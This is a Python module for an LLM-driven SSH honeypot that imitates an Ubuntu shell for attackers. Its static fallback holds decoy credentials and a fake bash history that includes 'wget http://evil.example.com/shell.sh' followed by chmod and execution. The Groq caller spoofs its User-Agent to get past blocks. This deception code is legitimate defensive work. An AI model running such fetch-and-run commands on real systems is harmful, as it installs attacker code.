# ============================================================
#  engine/persona_engine.py  —  LLM Persona Engine
#  Adaptive Generative AI Honeypot  |  Module 2
#
#  Backends (in order of preference):
#    groq     → Groq Cloud  (Llama 3.3 70B) — tries multiple methods
#    openai   → OpenAI API
#    ollama   → Local Ollama
#    fallback → Static responses (no API)
# ============================================================

import json
import urllib.request
import urllib.error
import http.client
import ssl
import os

from engine.context_manager import context_manager
from engine.prompt_builder  import build_system_prompt, build_safety_suffix
from engine.response_filter import filter_response
from personas.persona_loader import get_persona
from config import settings


# ── Dynamic persona reader ────────────────────────────────
def _get_active_persona_id() -> str:
    """
    Read the active persona from the dashboard state file on every
    new session. This lets persona switches from the dashboard take
    effect immediately, with no container restart required.
    Falls back to settings.ACTIVE_PERSONA if the file is missing.
    """
    try:
        log_dir = os.environ.get(
            "LOG_DIR",
            os.path.join(os.path.dirname(os.path.dirname(__file__)), "logs")
        )
        state_file = os.path.join(log_dir, "persona_state.json")
        if os.path.isfile(state_file):
            with open(state_file, encoding="utf-8") as f:
                pid = json.load(f).get("active", "")
            if pid:
                return pid
    except Exception:
        pass
    return getattr(settings, "ACTIVE_PERSONA", "ubuntu_server")


# ── Groq API caller — multiple methods to bypass 1010 blocks ─

def _call_groq(system_prompt: str, history: list) -> str:
    api_key = getattr(settings, "GROQ_API_KEY", "")
    if not api_key or api_key == "gsk_YOUR_KEY_HERE":
        raise RuntimeError(
            "GROQ_API_KEY not set. Edit config/settings.py"
        )

    model    = getattr(settings, "GROQ_MODEL", "llama-3.3-70b-versatile")
    messages = [{"role": "system", "content": system_prompt}] + history
    payload  = json.dumps({
        "model":       model,
        "messages":    messages,
        "max_tokens":  400,
        "temperature": 0.6,
    }).encode("utf-8")

    headers = {
        "Content-Type":  "application/json",
        "Authorization": f"Bearer {api_key}",
        "User-Agent":    "python-httpx/0.27.0",
        "Accept":        "application/json",
    }

    # Method 1: http.client (bypasses some urllib proxy issues)
    try:
        ctx = ssl.create_default_context()
        conn = http.client.HTTPSConnection("api.groq.com", context=ctx, timeout=30)
        conn.request("POST", "/openai/v1/chat/completions",
                     body=payload, headers=headers)
        resp = conn.getresponse()
        body = resp.read().decode("utf-8")
        conn.close()

        if resp.status == 200:
            data = json.loads(body)
            return data["choices"][0]["message"]["content"] or ""
        elif resp.status == 401:
            raise RuntimeError(f"Invalid API key (401). Check GROQ_API_KEY in settings.py")
        elif resp.status == 429:
            raise RuntimeError(f"Rate limit hit (429). Wait a moment.")
        else:
            raise RuntimeError(f"Groq HTTP {resp.status}: {body[:200]}")

    except RuntimeError:
        raise
    except Exception as e:
        raise RuntimeError(f"Connection failed: {e}")


# ── OpenAI backend ───────────────────────────────────────────

def _call_openai(system_prompt: str, history: list) -> str:
    try:
        from openai import OpenAI
    except ImportError:
        raise RuntimeError("Run: pip install openai")
    client   = OpenAI(api_key=settings.OPENAI_API_KEY)
    messages = [{"role": "system", "content": system_prompt}] + history
    resp = client.chat.completions.create(
        model=getattr(settings, "OPENAI_MODEL", "gpt-4o-mini"),
        messages=messages,
        max_tokens=400,
        temperature=0.6,
    )
    return resp.choices[0].message.content or ""


# ── Ollama backend ───────────────────────────────────────────

def _call_ollama(system_prompt: str, history: list) -> str:
    url      = getattr(settings, "OLLAMA_URL", "http://localhost:11434") + "/api/chat"
    model    = getattr(settings, "OLLAMA_MODEL", "llama3")
    messages = [{"role": "system", "content": system_prompt}] + history
    payload  = json.dumps({
        "model": model, "messages": messages,
        "stream": False, "options": {"temperature": 0.6, "num_predict": 400}
    }).encode()
    req = urllib.request.Request(url, data=payload,
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=30) as r:
        return json.loads(r.read())["message"]["content"]


# ── Static fallback ──────────────────────────────────────────

def _static_fallback(command: str, ctx) -> str:
    import random

    FAKE_FS = {
        "/home/user":           ["Desktop", "Documents", "Downloads", ".bash_history", ".ssh"],
        "/home/user/Documents": ["report.pdf", "notes.txt", "credentials_backup.txt"],
        "/home/user/.ssh":      ["authorized_keys", "known_hosts"],
        "/etc":                 ["passwd", "shadow", "hostname", "hosts", "crontab", "ssh", "nginx"],
        "/var/www/html":        ["index.html", "wp-config.php", "README.md"],
        "/tmp":                 ["sess_a3f2", "upload.sh", ".nfs00001"],
        "/root":                ["Permission denied"],
    }

    cmd   = command.strip()
    parts = cmd.split()
    base  = parts[0].lower() if parts else ""
    args  = parts[1:] if len(parts) > 1 else []
    arg_s = " ".join(args)

    if base == "whoami":   return ctx.username
    if base == "pwd":      return ctx.current_dir
    if base == "uname":    return "Linux ubuntu-server 5.4.0-182-generic #202-Ubuntu SMP x86_64 GNU/Linux"
    if base == "id":       return f"uid=1000({ctx.username}) gid=1000({ctx.username}) groups=1000({ctx.username}),4(adm),27(sudo)"
    if base == "date":     return "Mon Apr 14 23:00:01 UTC 2026"
    if base == "uptime":   return " 23:00:01 up 42 days, 3:11, 1 user, load average: 0.08, 0.12"
    if base == "hostname": return ctx.persona.get("hostname", "ubuntu-server")
    if base in ("exit", "logout", "quit"): return "__EXIT__"
    if base == "clear":    return "\033[2J\033[H"
    if base == "env":
        return (f"SHELL=/bin/bash\nPWD={ctx.current_dir}\n"
                f"HOME=/home/{ctx.username}\nUSER={ctx.username}\n"
                f"PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\n"
                f"LANG=en_US.UTF-8\nTERM=xterm-256color")

    if base == "cd":
        target = arg_s or f"/home/{ctx.username}"
        if target == "..":
            ctx.current_dir = os.path.dirname(ctx.current_dir) or "/"
        elif target == "~":
            ctx.current_dir = f"/home/{ctx.username}"
        elif target.startswith("/"):
            ctx.current_dir = target
        else:
            ctx.current_dir = os.path.join(ctx.current_dir, target)
        return ""

    if base == "ls":
        path  = arg_s.replace("-la","").replace("-l","").replace("-a","").strip() or ctx.current_dir
        files = FAKE_FS.get(path, FAKE_FS.get(ctx.current_dir, ["(empty)"]))
        if "-l" in cmd:
            lines = [f"total {random.randint(20,80)}"]
            for f in files:
                lines.append(f"-rw-r--r-- 1 {ctx.username} {ctx.username} "
                             f"{random.randint(100,99999):>6}  Apr 10 14:22  {f}")
            return "\n".join(lines)
        return "  ".join(files)

    if base == "cat":
        if "/etc/passwd"   in cmd: return (f"root:x:0:0:root:/root:/bin/bash\n"
                                            f"daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
                                            f"{ctx.username}:x:1000:1000::/home/{ctx.username}:/bin/bash\n"
                                            f"www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n"
                                            f"mysql:x:112:117:MySQL Server,,,:/nonexistent:/bin/false")
        if "/etc/shadow"   in cmd: return "cat: /etc/shadow: Permission denied"
        if ".bash_history" in cmd: return ("ls -la\ncat /etc/passwd\n"
                                            "wget http://evil.example.com/shell.sh\n"
                                            "chmod +x shell.sh\n./shell.sh\nhistory")
        if "credentials"   in cmd: return "admin:SuperSecretPass123\nbackup_user:backup2024!\ndb_root:Mysql@Root99"
        if "wp-config"     in cmd: return ("<?php\n"
                                            "define('DB_NAME', 'wordpress_db');\n"
                                            "define('DB_USER', 'wp_user');\n"
                                            "define('DB_PASSWORD', 'W0rdPr3ss_S3cr3t!');\n"
                                            "define('DB_HOST', 'localhost');\n?>")
        return f"cat: {arg_s}: No such file or directory"

    if base == "sudo":
        return ("[sudo] password for user: \n"
                "Sorry, try again.\n"
                "[sudo] password for user: \n"
                "Sorry, try again.\n"
                "sudo: 3 incorrect password attempts")
    if base == "su":      return "Password: \nsu: Authentication failure"
    if base == "ps":
        return ("USER       PID %CPU %MEM    VSZ   RSS TTY STAT START   TIME COMMAND\n"
                "root         1  0.0  0.1 169024 13052 ?   Ss   Apr10   0:04 /sbin/init\n"
                "root       456  0.0  0.0  72300  5400 ?   Ss   Apr10   0:00 /usr/sbin/sshd\n"
                "www-data   812  0.0  0.2 421244 22140 ?   S    Apr10   0:15 /usr/sbin/apache2\n"
                "mysql      899  0.1  1.4 1832040 119288 ? Sl   Apr10   5:32 /usr/sbin/mysqld\n"
                f"user      {random.randint(1000,9999)}  0.0  0.0  20248  3012 pts/0 Ss 23:00 0:00 -bash")
    if base == "ifconfig" or cmd == "ip a":
        return ("eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500\n"
                "        inet 10.0.2.15  netmask 255.255.255.0  broadcast 10.0.2.255\n"
                "        ether 08:00:27:3a:b1:c2  txqueuelen 1000  (Ethernet)\n"
                "lo: flags=73<UP,LOOPBACK,RUNNING>  mtu 65536\n"
                "        inet 127.0.0.1  netmask 255.0.0.0")
    if base == "netstat" or "ss -tulnp" in cmd:
        return ("Proto Recv-Q Send-Q Local Address   State\n"
                "tcp        0      0 0.0.0.0:22      LISTEN\n"
                "tcp        0      0 0.0.0.0:80      LISTEN\n"
                "tcp        0      0 127.0.0.1:3306  LISTEN\n"
                "tcp        0      0 0.0.0.0:443     LISTEN")
    if base == "find" and ("perm -4000" in cmd or "suid" in cmd):
        return ("/usr/bin/newgrp\n/usr/bin/passwd\n/usr/bin/chfn\n"
                "/usr/bin/sudo\n/usr/bin/pkexec\n/bin/mount\n/bin/su")
    if base == "history":
        return ("1  ls -la\n2  cat /etc/passwd\n3  uname -a\n"
                "4  wget http://evil.example.com/shell.sh\n"
                "5  chmod +x shell.sh\n6  ./shell.sh\n7  history")
    if base in ("python3", "python"):
        return "Python 3.8.10 (default, Nov 14 2022, 12:59:47)\n[GCC 9.4.0] on linux"
    if base == "mysql":
        return "ERROR 1045 (28000): Access denied for user 'user'@'localhost' (using password: NO)"

    return f"bash: {parts[0]}: command not found"


# ── Main Engine ──────────────────────────────────────────────

class PersonaEngine:

    def __init__(self):
        self.backend      = getattr(settings, "LLM_BACKEND", "fallback")
        self.persona_name = _get_active_persona_id()
        self.persona      = get_persona(self.persona_name)
        self._print_startup()

    def _load_current_persona(self):
        """Re-read the active persona from the state file. Called on every
        new connection so dashboard switches apply without a restart."""
        pid = _get_active_persona_id()
        if pid != self.persona_name:
            self.persona_name = pid
            self.persona      = get_persona(pid)
            print(f"  [ENGINE] Persona switched -> {self.persona['display_name']}")
        return self.persona

    def _print_startup(self):
        print(f"  [ENGINE] Backend    : {self.backend.upper()}")
        print(f"  [ENGINE] Persona    : {self.persona['display_name']}")
        if self.backend == "groq":
            model   = getattr(settings, "GROQ_MODEL", "llama-3.3-70b-versatile")
            api_key = getattr(settings, "GROQ_API_KEY", "")
            masked  = (api_key[:8] + "..." + api_key[-4:]) if len(api_key) > 12 else "NOT SET ⚠"
            print(f"  [ENGINE] Model      : {model}")
            print(f"  [ENGINE] API Key    : {masked}")
        elif self.backend == "openai":
            print(f"  [ENGINE] Model      : {getattr(settings,'OPENAI_MODEL','gpt-4o-mini')}")
        elif self.backend == "ollama":
            print(f"  [ENGINE] Model      : {getattr(settings,'OLLAMA_MODEL','llama3')}")
        else:
            print(f"  [ENGINE] Mode       : Static fallback (no API)")

    def create_session_context(self, session_id: str):
        return context_manager.create(session_id, self._load_current_persona())

    def get_session_context(self, session_id: str):
        return context_manager.get(session_id)

    def close_session_context(self, session_id: str):
        context_manager.remove(session_id)

    def get_response(self, command: str, session_id: str) -> str:
        ctx = context_manager.get(session_id)
        if ctx is None:
            ctx = context_manager.create(session_id, self._load_current_persona())

        cmd = command.strip()
        if cmd in ("exit", "logout", "quit"):
            return "__EXIT__"
        if cmd.startswith("cd") and (len(cmd) == 2 or cmd[2] == " "):
            return self._handle_cd(cmd, ctx)

        ctx.add_command(command)
        response = self._generate(command, ctx)
        ctx.add_response(response)
        return response

    def _handle_cd(self, command: str, ctx) -> str:
        parts  = command.split()
        target = parts[1] if len(parts) > 1 else f"/home/{ctx.username}"
        if target == "..":
            ctx.current_dir = os.path.dirname(ctx.current_dir) or "/"
        elif target == "~":
            ctx.current_dir = f"/home/{ctx.username}"
        elif target.startswith("/"):
            ctx.current_dir = target
        else:
            ctx.current_dir = os.path.join(ctx.current_dir, target)
        ctx.add_command(command)
        ctx.add_response("")
        return ""

    def _generate(self, command: str, ctx) -> str:
        system_prompt = build_system_prompt(self.persona, ctx) + build_safety_suffix()
        history       = ctx.get_history()
        try:
            if self.backend == "groq":
                return filter_response(_call_groq(system_prompt, history), self.persona)
            elif self.backend == "openai":
                return filter_response(_call_openai(system_prompt, history), self.persona)
            elif self.backend == "ollama":
                return filter_response(_call_ollama(system_prompt, history), self.persona)
            else:
                return _static_fallback(command, ctx)
        except Exception as e:
            print(f"  [ENGINE] ⚠  Error ({self.backend}): {e}")
            print(f"  [ENGINE]    Falling back to static responses")
            return _static_fallback(command, ctx)


# ── Global singleton ─────────────────────────────────────────
engine = PersonaEngine()


def get_response(command: str, session) -> str:
    return engine.get_response(command, session.id)
